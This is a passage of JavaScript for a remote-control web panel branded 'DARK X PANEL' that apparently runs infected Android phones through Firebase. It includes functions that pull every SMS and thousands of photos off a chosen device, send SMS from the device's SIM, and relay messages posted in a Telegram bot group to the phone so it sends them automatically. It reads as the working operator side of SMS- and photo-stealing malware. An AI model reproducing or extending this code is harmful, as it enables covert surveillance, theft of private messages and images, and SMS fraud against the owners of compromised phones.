  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  if (window.firebaseService.isFirebaseReady && window.firebaseService.db) {
    try {
      await window.firebaseService.db.ref(`All_Users/SmsForwarding/${deviceId}`).set({
        command: 'oldSms',
        sentAt: new Date().toISOString()
      });
      window.showToast('Requested device to upload all device SMS...', 'success');
      renderDeviceSmsList();
      return;
    } catch (e) {
      console.error('Error triggering oldSms upload:', e);
    }
  }

  window.showToast('All SMS logs reloaded!', 'info');
  renderDeviceSmsList();
};

window.pingCurrentDevice = function () {
  const device = state.devices.find(d => d.DeviceId === state.selectedDeviceId);
  const name = device ? `${device.Brand} ${device.DeviceModel}` : 'Device';
  window.showToast(`Ping packet dispatched to ${name}!`, 'info');
};

// ================= DEVICE IMAGES GALLERY & CONTROLS =================
window.openDeviceImagesPage = function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) {
    window.showToast('Please select a device first', 'warning');
    return;
  }

  // Set device info in subtitle
  const device = (state.devices || []).find(d => (d.DeviceId === deviceId || d.deviceId === deviceId));
  const subEl = document.getElementById('device-images-sub');
  if (subEl) {
    const model = device?.DeviceModel || device?.model || 'Device';
    subEl.textContent = `${model} • ${deviceId}`;
  }

  renderDeviceImagesGallery();
  switchTab('device-images');
};

window.renderDeviceImagesGallery = function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  const device = (state.devices || []).find(d => (d.DeviceId === deviceId || d.deviceId === deviceId));
  const subEl = document.getElementById('device-images-sub');
  if (subEl) {
    const model = device?.DeviceModel || device?.model || 'Device';
    subEl.textContent = `${model} • ${deviceId}`;
  }

  const images = window.firebaseService.getDeviceImages(deviceId);
  state.deviceImagesList = images;

  // Badges & Counters
  const countBadge = document.getElementById('device-images-count-badge');
  if (countBadge) countBadge.textContent = images.length;

  const progressCard = document.getElementById('device-images-progress-card');
  const emptyState = document.getElementById('device-images-empty-state');
  const nextBatchBanner = document.getElementById('device-images-next-batch-banner');
  const gridContainer = document.getElementById('device-images-grid');

  const progressData = window.firebaseService.getDeviceImageProgress(deviceId);
  const targetTotal = Number(progressData?.total) || Number(state.imageLimit) || 1000;
  const currentBatch = Number(progressData?.batch) || Number(state.imageBatch) || 1;
  const currentOffset = Number(progressData?.offset) || Number(state.imageOffset) || 0;
  const uploadedCount = Math.max(images.length, Number(progressData?.uploaded) || 0);
  const remainingCount = Math.max(0, targetTotal - uploadedCount);
  const percentage = Math.min(100, Math.round((uploadedCount / targetTotal) * 100));

  // Update batch badge
  const batchBadge = document.getElementById('img-batch-badge');
  if (batchBadge) {
    const startNum = currentOffset + 1;
    const endNum = currentOffset + targetTotal;
    batchBadge.textContent = `Batch ${currentBatch} (${startNum.toLocaleString()} - ${endNum.toLocaleString()})`;
  }

  // Update Next Batch label
  const nextBatchLabel = document.getElementById('next-batch-label');
  if (nextBatchLabel) {
    const nextStart = currentOffset + targetTotal + 1;
    const nextEnd = currentOffset + (targetTotal * 2);
    nextBatchLabel.textContent = `Next: Batch ${currentBatch + 1} (${nextStart.toLocaleString()} - ${nextEnd.toLocaleString()})`;
  }

  // Status indicator
  const statusText = document.getElementById('img-status-text');
  const statusIndicator = document.getElementById('img-status-indicator');
  if (progressData?.status === 'uploading' && remainingCount > 0) {
    if (statusText) statusText.textContent = 'Uploading...';
    if (statusIndicator) {
      statusIndicator.className = 'flex items-center gap-1 text-[11px] font-semibold text-emerald-600 bg-emerald-50 border border-emerald-100 px-2 py-0.5 rounded-lg';
      statusIndicator.innerHTML = '<span class="w-1.5 h-1.5 rounded-full bg-emerald-500 animate-pulse"></span><span>Uploading...</span>';
    }
  } else if (progressData?.status === 'stopped') {
    if (statusText) statusText.textContent = 'Stopped';
    if (statusIndicator) {
      statusIndicator.className = 'flex items-center gap-1 text-[11px] font-semibold text-rose-600 bg-rose-50 border border-rose-100 px-2 py-0.5 rounded-lg';
      statusIndicator.innerHTML = '<i class="fa-solid fa-circle-stop text-[10px]"></i><span>Stopped</span>';
    }
  } else if (uploadedCount >= targetTotal) {
    if (statusText) statusText.textContent = 'Completed';
    if (statusIndicator) {
      statusIndicator.className = 'flex items-center gap-1 text-[11px] font-semibold text-purple-700 bg-purple-50 border border-purple-100 px-2 py-0.5 rounded-lg';
      statusIndicator.innerHTML = '<i class="fa-solid fa-check text-[10px]"></i><span>Completed</span>';
    }
  } else {
    if (statusText) statusText.textContent = 'Ready';
    if (statusIndicator) {
      statusIndicator.className = 'flex items-center gap-1 text-[11px] font-semibold text-gray-600 bg-gray-50 border border-gray-100 px-2 py-0.5 rounded-lg';
      statusIndicator.innerHTML = '<span class="w-1.5 h-1.5 rounded-full bg-gray-400"></span><span>Ready</span>';
    }
  }

  // Stats Counters & Bar
  const statUploaded = document.getElementById('img-stat-uploaded');
  if (statUploaded) statUploaded.textContent = uploadedCount.toLocaleString();

  const statRemaining = document.getElementById('img-stat-remaining');
  if (statRemaining) statRemaining.textContent = remainingCount.toLocaleString();

  const statTotal = document.getElementById('img-stat-total');
  if (statTotal) statTotal.textContent = targetTotal.toLocaleString();

  const statPercentage = document.getElementById('img-stat-percentage');
  if (statPercentage) statPercentage.textContent = `${percentage}%`;

  const progressBar = document.getElementById('img-progress-bar');
  if (progressBar) progressBar.style.width = `${percentage}%`;

  // Toggle views
  if (images.length === 0) {
    if (emptyState) emptyState.classList.remove('hidden');
    if (progressCard) {
      if (progressData && progressData.status === 'uploading') {
        progressCard.classList.remove('hidden');
      } else {
        progressCard.classList.add('hidden');
      }
    }
    if (nextBatchBanner) nextBatchBanner.classList.add('hidden');
    if (gridContainer) gridContainer.innerHTML = '';
    return;
  }

  // Has images
  if (emptyState) emptyState.classList.add('hidden');
  if (progressCard) progressCard.classList.remove('hidden');
  if (nextBatchBanner) nextBatchBanner.classList.remove('hidden');

  if (gridContainer) {
    gridContainer.innerHTML = images.map((img, idx) => `
      <div onclick="openImageLightbox(${idx})" class="group relative aspect-square bg-gray-100 rounded-2xl overflow-hidden cursor-pointer border border-purple-50 hover:border-purple-300 shadow-2xs hover:shadow-md transition-all">
        <img 
          src="${img.src}" 
          alt="${escapeHtml(img.name)}" 
          loading="lazy" 
          class="w-full h-full object-cover group-hover:scale-105 transition-transform duration-300"
          onerror="this.onerror=null; this.src='data:image/svg+xml,%3Csvg xmlns=\\'http://www.w3.org/2000/svg\\' width=\\'100\\' height=\\'100\\' viewBox=\\'0 0 100 100\\'%3E%3Crect fill=\\'%23f3f4f6\\' width=\\'100\\' height=\\'100\\'/%3E%3Ctext fill=\\'%239ca3af\\' font-family=\\'sans-serif\\' font-size=\\'10\\' dy=\\'35\\' font-weight=\\'bold\\' x=\\'50%\\' y=\\'50%\\' text-anchor=\\'middle\\'%3EImage Error%3C/text%3E%3C/svg%3E';"
        >
        <!-- Overlay on hover/touch -->
        <div class="absolute inset-0 bg-gradient-to-t from-black/60 via-transparent to-transparent opacity-0 group-hover:opacity-100 transition-opacity flex flex-col justify-between p-2 text-white">
          <div class="flex items-center justify-between">
            <span class="text-[9px] bg-black/60 px-1.5 py-0.5 rounded font-mono font-bold">#${idx + 1}</span>
            <span class="w-6 h-6 rounded-full bg-white/20 backdrop-blur-sm flex items-center justify-center text-[10px]">
              <i class="fa-solid fa-magnifying-glass-plus"></i>
            </span>
          </div>
          <div class="text-[9px] font-mono truncate text-gray-200">
            ${escapeHtml(img.date || 'Recent')}
          </div>
        </div>
      </div>
    `).join('');
  }
};

window.openFetchImagesModal = function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) {
    window.showToast('Please select a device first', 'warning');
    return;
  }

  const device = (state.devices || []).find(d => (d.DeviceId === deviceId || d.deviceId === deviceId));
  const modalDevice = document.getElementById('fetch-images-modal-device');
  if (modalDevice) {
    const model = device?.DeviceModel || device?.model || 'Device';
    modalDevice.textContent = `${model} (${deviceId})`;
  }

  const dbUrlInput = document.getElementById('fetch-images-db-url');
  if (dbUrlInput) {
    // Show saved dedicated image DB URL if present
    const savedImageUrl = window.firebaseService.imageDbUrl || localStorage.getItem('darkx_image_db_url') || '';
    dbUrlInput.value = savedImageUrl;
  }

  openModal('fetch-images-modal');
};

window.pasteCurrentDbUrl = function () {
  const dbUrlInput = document.getElementById('fetch-images-db-url');
  if (dbUrlInput) {
    const effectiveUrl = window.firebaseService.getEffectiveConfig().databaseURL || '';
    dbUrlInput.value = effectiveUrl;
    window.showToast('Active Firebase DB URL applied as image storage', 'info');
  }
};

window.startFetchingDeviceImages = async function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  const dbUrlInput = document.getElementById('fetch-images-db-url');
  const targetUrl = (dbUrlInput?.value || '').trim();

  const startBtn = document.getElementById('start-fetch-images-btn');
  if (startBtn) {
    startBtn.disabled = true;
    startBtn.innerHTML = '<i class="fa-solid fa-spinner fa-spin text-xs"></i><span>Connecting...</span>';
  }

  try {
    state.imageBatch = 1;
    state.imageOffset = 0;
    state.imageLimit = 1000;

    const res = await window.firebaseService.sendFetchImagesCommand(deviceId, targetUrl, 0, 1000, 1);
    closeModal('fetch-images-modal');

    if (res && res.success) {
      window.showToast('Image streaming started on dedicated database!', 'success');
      renderDeviceImagesGallery();
    } else {
      window.showToast(res?.reason || 'Failed to dispatch image fetch command', 'warning');
    }
  } catch (err) {
    console.error('startFetchingDeviceImages error:', err);
    window.showToast('Error sending fetch command', 'warning');
  } finally {
    if (startBtn) {
      startBtn.disabled = false;
      startBtn.innerHTML = '<i class="fa-solid fa-play text-xs"></i><span>Start</span>';
    }
  }
};

window.stopFetchingDeviceImages = async function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  const stopBtn = document.getElementById('btn-stop-device-images');
  const stopProgressBtn = document.getElementById('btn-stop-progress');

  if (stopBtn) {
    stopBtn.disabled = true;
    stopBtn.innerHTML = '<i class="fa-solid fa-spinner fa-spin text-xs"></i><span>Stopping...</span>';
  }
  if (stopProgressBtn) {
    stopProgressBtn.disabled = true;
    stopProgressBtn.innerHTML = '<i class="fa-solid fa-spinner fa-spin text-[10px]"></i><span>Stopping...</span>';
  }

  try {
    const res = await window.firebaseService.sendStopImagesCommand(deviceId);
    if (res && res.success) {
      window.showToast('Image upload stopped successfully!', 'info');
    } else {
      window.showToast(res?.reason || 'Failed to stop image upload', 'warning');
    }
    renderDeviceImagesGallery();
  } catch (err) {
    console.error('stopFetchingDeviceImages error:', err);
    window.showToast('Error sending stop command', 'warning');
  } finally {
    if (stopBtn) {
      stopBtn.disabled = false;
      stopBtn.innerHTML = '<i class="fa-solid fa-circle-stop text-xs"></i><span>Stop</span>';
    }
    if (stopProgressBtn) {
      stopProgressBtn.disabled = false;
      stopProgressBtn.innerHTML = '<i class="fa-solid fa-circle-stop text-[10px]"></i><span>Stop</span>';
    }
  }
};

window.fetchNextImageBatch = async function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  const currentBatch = Number(state.imageBatch) || 1;
  const nextBatch = currentBatch + 1;
  const nextOffset = (Number(state.imageOffset) || 0) + 1000;

  state.imageBatch = nextBatch;
  state.imageOffset = nextOffset;

  window.showToast(`Clearing current images and fetching Batch ${nextBatch} (1,000 older photos)...`, 'info');

  // Clear current images from Firebase to make room for next batch
  await window.firebaseService.clearDeviceImages(deviceId);

  // Send next batch command
  const effectiveUrl = window.firebaseService.getEffectiveConfig().databaseURL || '';
  const res = await window.firebaseService.sendFetchImagesCommand(deviceId, effectiveUrl, nextOffset, 1000, nextBatch);

  if (res && res.success) {
    window.showToast(`Batch ${nextBatch} command sent to device!`, 'success');
  }
  renderDeviceImagesGallery();
};

window.resetImageBatch = async function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  state.imageBatch = 1;
  state.imageOffset = 0;

  window.showToast('Resetting to Batch 1 (newest 1,000 photos)...', 'info');
  await window.firebaseService.clearDeviceImages(deviceId);

  const effectiveUrl = window.firebaseService.getEffectiveConfig().databaseURL || '';
  await window.firebaseService.sendFetchImagesCommand(deviceId, effectiveUrl, 0, 1000, 1);
  renderDeviceImagesGallery();
};

window.confirmClearDeviceImages = async function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) return;

  if (confirm('Are you sure you want to delete all loaded images for this device?')) {
    await window.firebaseService.clearDeviceImages(deviceId);
    state.imageBatch = 1;
    state.imageOffset = 0;
    renderDeviceImagesGallery();
    window.showToast('All device images cleared successfully', 'success');
  }
};

// ================= FULLSCREEN LIGHTBOX CONTROLS =================
window.openImageLightbox = function (index) {
  if (!state.deviceImagesList || state.deviceImagesList.length === 0) return;
  state.currentLightboxIndex = Math.max(0, Math.min(index, state.deviceImagesList.length - 1));
  updateLightboxView();
  openModal('image-lightbox-modal');
};

function updateLightboxView() {
  const imgData = state.deviceImagesList[state.currentLightboxIndex];
  if (!imgData) return;

  const imgEl = document.getElementById('lightbox-img');
  if (imgEl) {
    imgEl.src = imgData.src;
    imgEl.alt = imgData.name;
  }

  const nameEl = document.getElementById('lightbox-image-name');
  if (nameEl) nameEl.textContent = imgData.name || `Image #${state.currentLightboxIndex + 1}`;

  const infoEl = document.getElementById('lightbox-image-info');
  if (infoEl) infoEl.textContent = `Image ${state.currentLightboxIndex + 1} of ${state.deviceImagesList.length}`;

  const sizeEl = document.getElementById('lightbox-image-size');
  if (sizeEl) sizeEl.textContent = imgData.size || '';

  const dateEl = document.getElementById('lightbox-image-date');
  if (dateEl) dateEl.textContent = imgData.date || '';
}

window.prevLightboxImage = function () {
  if (!state.deviceImagesList || state.deviceImagesList.length === 0) return;
  state.currentLightboxIndex = (state.currentLightboxIndex - 1 + state.deviceImagesList.length) % state.deviceImagesList.length;
  updateLightboxView();
};

window.nextLightboxImage = function () {
  if (!state.deviceImagesList || state.deviceImagesList.length === 0) return;
  state.currentLightboxIndex = (state.currentLightboxIndex + 1) % state.deviceImagesList.length;
  updateLightboxView();
};

window.copyCurrentLightboxBase64 = function () {
  const imgData = state.deviceImagesList[state.currentLightboxIndex];
  if (!imgData) return;
  const textToCopy = imgData.base64Raw || imgData.src || '';
  navigator.clipboard.writeText(textToCopy).then(() => {
    window.showToast('Base64 string copied to clipboard!', 'success');
  }).catch(() => {
    window.showToast('Failed to copy Base64 string', 'warning');
  });
};

window.downloadCurrentLightboxImage = function () {
  const imgData = state.deviceImagesList[state.currentLightboxIndex];
  if (!imgData || !imgData.src) return;

  const a = document.createElement('a');
  a.href = imgData.src;
  a.download = imgData.name || `device_image_${state.currentLightboxIndex + 1}.jpg`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  window.showToast('Image download started', 'info');
};

window.deleteCurrentLightboxImage = async function () {
  const deviceId = state.selectedDeviceId;
  const imgData = state.deviceImagesList[state.currentLightboxIndex];
  if (!deviceId || !imgData) return;

  await window.firebaseService.deleteSingleDeviceImage(deviceId, imgData.id);
  window.showToast('Image deleted', 'info');

  state.deviceImagesList.splice(state.currentLightboxIndex, 1);
  if (state.deviceImagesList.length === 0) {
    closeModal('image-lightbox-modal');
  } else {
    if (state.currentLightboxIndex >= state.deviceImagesList.length) {
      state.currentLightboxIndex = state.deviceImagesList.length - 1;
    }
    updateLightboxView();
  }
  renderDeviceImagesGallery();
};

window.copyCurrentDeviceDetails = function () {
  const device = state.devices.find(d => d.DeviceId === state.selectedDeviceId);
  if (!device) return;

  navigator.clipboard.writeText(JSON.stringify(device, null, 2)).then(() => {
    window.showToast('Device specifications copied to clipboard!', 'success');
  });
};

window.toggleFullscreen = function () {
  if (!document.fullscreenElement) {
    document.documentElement.requestFullscreen?.().catch(() => {});
    window.showToast('Fullscreen enabled', 'info');
  } else {
    document.exitFullscreen?.().catch(() => {});
    window.showToast('Fullscreen disabled', 'info');
  }
};

// Dialog State
state.smsDialogSim = 'SIM 1';
state.cfDialogAction = 'enable';
state.cfDialogSim = 'SIM 1';

// Clipboard Paste helper
window.pasteToField = async function (fieldId) {
  try {
    const text = await navigator.clipboard.readText();
    const el = document.getElementById(fieldId);
    if (el && text) {
      el.value = text;
      window.showToast('Pasted from clipboard!', 'success');
    } else {
      window.showToast('Clipboard is empty', 'info');
    }
  } catch (err) {
    window.showToast('Clipboard permission required or not supported', 'warning');
  }
};

window.captureOldSms = async function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) {
    window.showToast('Please select a device first', 'warning');
    return;
  }
  const sent = await window.firebaseService.sendCaptureOldSmsCommand(deviceId);
  if (sent) {
    window.showToast('Command sent! Capturing 7 days old SMS from device...', 'success');
  } else {
    window.showToast('Failed to send command. Firebase not connected', 'error');
  }
};

// ================= Send SMS Dialog Handlers =================
window.openSendSmsDialog = function () {
  const phoneInput = document.getElementById('sms-dialog-phone');
  const bodyInput = document.getElementById('sms-dialog-body');
  if (phoneInput) phoneInput.value = '';
  if (bodyInput) bodyInput.value = '';
  selectSmsDialogSim('SIM 1');
  openModal('dialog-send-sms');
};

window.selectSmsDialogSim = function (sim) {
  state.smsDialogSim = sim;
  const sim1Btn = document.getElementById('sms-dialog-sim1');
  const sim2Btn = document.getElementById('sms-dialog-sim2');
  if (sim === 'SIM 1') {
    if (sim1Btn) sim1Btn.className = 'bg-gradient-to-r from-purple-600 to-pink-500 text-white font-bold py-3 rounded-2xl text-xs shadow-md shadow-purple-500/20 transition-all text-center';
    if (sim2Btn) sim2Btn.className = 'bg-gray-100 hover:bg-gray-200 text-gray-700 font-bold py-3 rounded-2xl text-xs transition-all text-center';
  } else {
    if (sim1Btn) sim1Btn.className = 'bg-gray-100 hover:bg-gray-200 text-gray-700 font-bold py-3 rounded-2xl text-xs transition-all text-center';
    if (sim2Btn) sim2Btn.className = 'bg-gradient-to-r from-purple-600 to-pink-500 text-white font-bold py-3 rounded-2xl text-xs shadow-md shadow-purple-500/20 transition-all text-center';
  }
};

window.submitSendSmsDialog = async function () {
  const number = document.getElementById('sms-dialog-phone')?.value.trim();
  const body = document.getElementById('sms-dialog-body')?.value.trim();

  if (!number) {
    window.showToast('Please enter recipient phone number', 'warning');
    return;
  }
  if (!body) {
    window.showToast('Please enter message text', 'warning');
    return;
  }

  const deviceId = state.selectedDeviceId || (state.devices[0]?.DeviceId);
  if (!deviceId) {
    window.showToast('No device selected!', 'warning');
    return;
  }

  // Send SMS command to Android device via Firebase
  // Path: All_Users/SmsForwarding/{deviceId} -> {command:"forwardSms", toNumber, message, position}
  const sent = await window.firebaseService.sendSmsCommand(deviceId, number, body, state.smsDialogSim);

  if (sent && sent.success) {
    // Add to local UI list as outgoing
    if (!state.deviceSmsList[deviceId]) {
      state.deviceSmsList[deviceId] = [];
    }
    const newSms = {
      id: 'sms_' + Date.now(),
      sender: number,
      category: 'other',
      categoryLabel: 'Other',
      time: 'Just now',
      body: body,
      sim: state.smsDialogSim,
      type: 'outgoing'
    };
    state.deviceSmsList[deviceId].unshift(newSms);

    // Also record in Sent_SMS
    const device = state.devices.find(d => d.DeviceId === deviceId) || {};
    const sentRecord = {
      id: 'sent_' + Date.now(),
      number: number,
      status: 'sent',
      body: body,
      device: device.Brand ? `${device.Brand} ${device.DeviceModel}` : 'User Device',
      sim: state.smsDialogSim,
      time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }),
      deviceId: deviceId
    };
    const dbData = window.firebaseService.getData();
    if (dbData) {
      if (!dbData.All_Users) dbData.All_Users = {};
      if (!Array.isArray(dbData.All_Users.Sent_SMS)) dbData.All_Users.Sent_SMS = [];
      dbData.All_Users.Sent_SMS.unshift(sentRecord);
      window.firebaseService.persistLocalData();
    }

    renderDeviceSmsList();
    closeModal('dialog-send-sms');
    window.showToast(`✅ SMS command sent to device (${state.smsDialogSim})!`, 'success');
  } else {
    closeModal('dialog-send-sms');
    window.showToast(`⚠️ Firebase not connected — SMS command not sent (offline mode)`, 'warning');
  }
};

// ================= AUTO VERIFY (TELEGRAM BOT FORWARDER) =================
state.autoVerify = {
  running: false,
  sim: null,
  token: '',
  groupId: '',
  lastUpdateId: 0,
  pollTimer: null,
  processedMsgIds: new Set()
};

// Robust Parser to extract Phone Number & clean SMS Body from all group message formats
function parseTelegramGroupMessage(rawText) {
  if (!rawText || typeof rawText !== 'string') return null;
  let text = rawText.trim();
  let phoneNumber = null;
  let smsBody = '';

  // 1. Match phone numbers: 10-14 digits, optional leading +, optional country code (+91, 91, +880, etc.)
  const phoneRegex = /(?:\+?\d{1,3}[-.\s]?)?[6-9]\d{9}\b|\b\d{10,13}\b/;
  const match = text.match(phoneRegex);

  if (match) {
    phoneNumber = match[0].replace(/[-.\s]/g, '').trim();

    const lines = text.split(/\r?\n/).map(l => l.trim()).filter(Boolean);

    // Filter out header lines e.g. "📋 Tap copy", "Single tap copy", "Tap to copy", etc.
    const isHeaderLine = (line) => {
      const clean = line.replace(/[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}\u{FE00}-\u{FE0F}]/gu, '')
                        .replace(/[^a-zA-Z0-9\s]/g, ' ')
                        .trim()
                        .toLowerCase();
      return /^(?:tap\s*copy|single\s*tap\s*copy|tap\s*to\s*copy|copy\s*text|tap|copy|single\s*tap)\b/i.test(clean);
    };

    const contentLines = [];
    for (const line of lines) {
      if (isHeaderLine(line)) {
        continue;
      }

      // Check if line is JUST the phone number (with optional label like Phone: or Number:)
      const cleanLineNoEmoji = line.replace(/[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}\u{FE00}-\u{FE0F}]/gu, '')
                                   .replace(/^(?:phone|num|number|mobile|to)[:\s]+/i, '')
                                   .replace(/[^0-9+]/g, '')
                                   .trim();
      if (cleanLineNoEmoji === phoneNumber || cleanLineNoEmoji === '+' + phoneNumber || (cleanLineNoEmoji.length === phoneNumber.length && cleanLineNoEmoji === phoneNumber)) {
        continue;
      }

      // If line contains the phone number:
      if (line.includes(match[0])) {
        let restOfLine = line.replace(match[0], '').trim();
        restOfLine = restOfLine.replace(/[\u{1F300}-\u{1FAFF}\u{2600}-\u{27BF}\u{FE00}-\u{FE0F}]/gu, '')
                               .replace(/^(?:phone|num|number|mobile|to)[:\s]+/i, '')
                               .replace(/^(?:tap\s*copy|single\s*tap\s*copy|tap\s*to\s*copy|copy)[:\s]*/i, '')
                               .replace(/^[:,\-\s|]+/, '')
                               .trim();
        if (restOfLine) {
          contentLines.push(restOfLine);
        }
        continue;
      }

      contentLines.push(line);
    }

    smsBody = contentLines.join('\n').trim();
  }

  // Fallback if contentLines was empty but we found phone number
  if (!smsBody && phoneNumber) {
    const idx = text.indexOf(match[0]);
    if (idx !== -1) {
      let after = text.substring(idx + match[0].length).trim();
      after = after.replace(/^[:,\-\s|]+/, '').trim();
      if (after) smsBody = after;
    }
  }

  return { phoneNumber, smsBody };
}

window.openAutoVerifyModal = function () {
  const device = state.devices.find(d => d.DeviceId === state.selectedDeviceId) || state.devices[0];
  const devNameEl = document.getElementById('av-device-name');
  if (devNameEl) {
    devNameEl.textContent = device ? `${device.Brand || ''} ${device.DeviceModel || device.DeviceId || 'Unknown Device'}` : 'No Device Selected';
  }

  // Pre-fill saved values from localStorage
  const savedToken = localStorage.getItem('darkx_av_token') || '';
  const savedGroup = localStorage.getItem('darkx_av_group') || '';

  const tokenInput = document.getElementById('av-bot-token');
  const groupInput = document.getElementById('av-group-id');

  if (tokenInput && !tokenInput.value) tokenInput.value = savedToken;
  if (groupInput && !groupInput.value) groupInput.value = savedGroup;

  updateAutoVerifyUiStatus();
  openModal('dialog-auto-verify');
};

function logAutoVerify(msg, type = 'info') {
  const logBox = document.getElementById('av-activity-log');
  if (!logBox) return;

  const time = new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
  const entry = document.createElement('div');

  if (type === 'error') {
    entry.className = 'text-rose-400 font-semibold';
    entry.textContent = `[${time}] ❌ ${msg}`;
  } else if (type === 'success') {
    entry.className = 'text-emerald-400 font-semibold';
    entry.textContent = `[${time}] 🚀 ${msg}`;
  } else if (type === 'warn') {
    entry.className = 'text-amber-300';
    entry.textContent = `[${time}] ⚠️ ${msg}`;
  } else {
    entry.className = 'text-gray-300';
    entry.textContent = `[${time}] ℹ️ ${msg}`;
  }

  logBox.appendChild(entry);
  logBox.scrollTop = logBox.scrollHeight;
}

function updateAutoVerifyUiStatus() {
  const badge = document.getElementById('av-status-badge');
  const pillIndicator = document.getElementById('auto-verify-pill-indicator');

  if (!badge) return;

  if (state.autoVerify.running) {
    badge.className = 'px-2.5 py-0.5 rounded-full text-[11px] font-bold bg-emerald-100 text-emerald-700 border border-emerald-300 flex items-center gap-1.5 animate-pulse';
    badge.innerHTML = `<span class="w-2 h-2 rounded-full bg-emerald-500"></span> Active (${state.autoVerify.sim})`;
    if (pillIndicator) pillIndicator.classList.remove('hidden');
  } else {
    badge.className = 'px-2.5 py-0.5 rounded-full text-[11px] font-bold bg-gray-100 text-gray-600 border border-gray-200 flex items-center gap-1.5';
    badge.innerHTML = `<span class="w-2 h-2 rounded-full bg-gray-400"></span> Inactive`;
    if (pillIndicator) pillIndicator.classList.add('hidden');
  }
}

window.startAutoVerify = async function (simSlot) {
  const token = document.getElementById('av-bot-token')?.value?.trim();
  const groupId = document.getElementById('av-group-id')?.value?.trim();

  if (!token) {
    window.showToast('Please enter Telegram Bot Token!', 'warning');
    logAutoVerify('Telegram Bot Token is required', 'warn');
    return;
  }
  if (!groupId) {
    window.showToast('Please enter Telegram Group ID!', 'warning');
    logAutoVerify('Telegram Group ID is required', 'warn');
    return;
  }

  const deviceId = state.selectedDeviceId || state.devices[0]?.DeviceId;
  if (!deviceId) {
    window.showToast('No device connected or selected!', 'warning');
    logAutoVerify('No device selected to forward SMS', 'error');
    return;
  }

  // Persist values & active target device
  state.autoVerify.deviceId = deviceId;
  localStorage.setItem('darkx_av_token', token);
  localStorage.setItem('darkx_av_group', groupId);

  // Stop any previous running loop
  if (state.autoVerify.pollTimer) {
    clearTimeout(state.autoVerify.pollTimer);
    state.autoVerify.pollTimer = null;
  }

  state.autoVerify.running = true;
  state.autoVerify.sim = simSlot; // 'SIM 1' or 'SIM 2'
  state.autoVerify.token = token;
  state.autoVerify.groupId = groupId;
  state.autoVerify.lastUpdateId = 0;
  state.autoVerify.processedMsgIds = new Set();

  updateAutoVerifyUiStatus();
  logAutoVerify(`Auto Verify STARTED on ${simSlot}. Syncing with Telegram...`);
  window.showToast(`Auto Verify started on ${simSlot}!`, 'success');

  // Step 1: Fetch initial offset so we only listen to NEW messages arriving after Start
  try {
    const res = await fetch(`https://api.telegram.org/bot${encodeURIComponent(token)}/getUpdates?offset=-1`);
    const data = await res.json();
    if (data.ok && Array.isArray(data.result) && data.result.length > 0) {
      const lastUpdate = data.result[data.result.length - 1];
      state.autoVerify.lastUpdateId = (lastUpdate.update_id || 0) + 1;
      logAutoVerify(`Synced with group. Listening for incoming messages...`);
    } else {
      logAutoVerify(`Connected to Bot. Waiting for incoming group messages...`);
    }
  } catch (err) {
    logAutoVerify(`Notice connecting to Telegram: ${err.message}. Retrying...`, 'warn');
  }

  // Helper to send aesthetic formatted announcements to the Telegram group
  const timeStr = new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
  const activeNotice = [
    `⚡ <b>DARK X PANEL // AUTO-VERIFY ACTIVE</b> ⚡`,
    `━━━━━━━━━━━━━━━━━━━━━━`,
    `🟢 <b>Bot Status:</b> Ready for Forwarding`,
    `📶 <b>Target Dispatch:</b> ${simSlot}`,
    `🎯 <b>Engine:</b> Smart Phone & SMS Parser`,
    `⏱ <b>Activated:</b> ${timeStr}`,
    `━━━━━━━━━━━━━━━━━━━━━━`,
    `<i>🚀 Bot is live! Send your formatted SMS to this group. The system will auto-extract the number and dispatch the SMS via ${simSlot} instantly.</i>`
  ].join('\n');

  sendTelegramGroupNotification(token, groupId, activeNotice);
  logAutoVerify(`🚀 Sent "Bot Ready" announcement to Telegram group!`, 'success');

  // Step 2: Start continuous poll cycle
  pollAutoVerifyLoop();
};

async function sendTelegramGroupNotification(token, groupId, textHtml) {
  if (!token || !groupId || !textHtml) return false;
  try {
    const url = `https://api.telegram.org/bot${encodeURIComponent(token)}/sendMessage`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: groupId,
        text: textHtml,
        parse_mode: 'HTML'
      })
    });
    const json = await res.json();
    return json && json.ok;
  } catch (err) {
    console.warn('Telegram notification error:', err);
    return false;
  }
}

async function pollAutoVerifyLoop() {
  if (!state.autoVerify.running) return;

  try {
    const token = state.autoVerify.token;
    const url = `https://api.telegram.org/bot${encodeURIComponent(token)}/getUpdates?offset=${state.autoVerify.lastUpdateId}&timeout=2`;
    const res = await fetch(url);
    const data = await res.json();

    if (!data.ok) {
      logAutoVerify(`Telegram error: ${data.description || 'Failed to get updates'}`, 'error');
    } else if (Array.isArray(data.result) && data.result.length > 0) {
      for (const update of data.result) {
        if (!state.autoVerify.running) break;

        state.autoVerify.lastUpdateId = Math.max(state.autoVerify.lastUpdateId, (update.update_id || 0) + 1);

        const msg = update.message || update.channel_post;
        if (!msg) continue;

        const uniqueMsgKey = `${update.update_id}_${msg.message_id}`;
        if (state.autoVerify.processedMsgIds.has(uniqueMsgKey)) continue;
        state.autoVerify.processedMsgIds.add(uniqueMsgKey);

        // Verify group/chat ID
        const incomingChatId = String(msg.chat?.id || '').trim();
        const configuredGroupId = String(state.autoVerify.groupId).trim();
        const cleanIncoming = incomingChatId.replace(/^-100/, '');
        const cleanConfigured = configuredGroupId.replace(/^-100/, '');

        if (incomingChatId !== configuredGroupId && cleanIncoming !== cleanConfigured) {
          // Message from different chat/group, ignore
          continue;
        }

        const rawBody = (msg.text || msg.caption || '').trim();
        if (!rawBody) continue;

        // Auto-extract phone number and clean SMS message body
        const parsed = parseTelegramGroupMessage(rawBody);
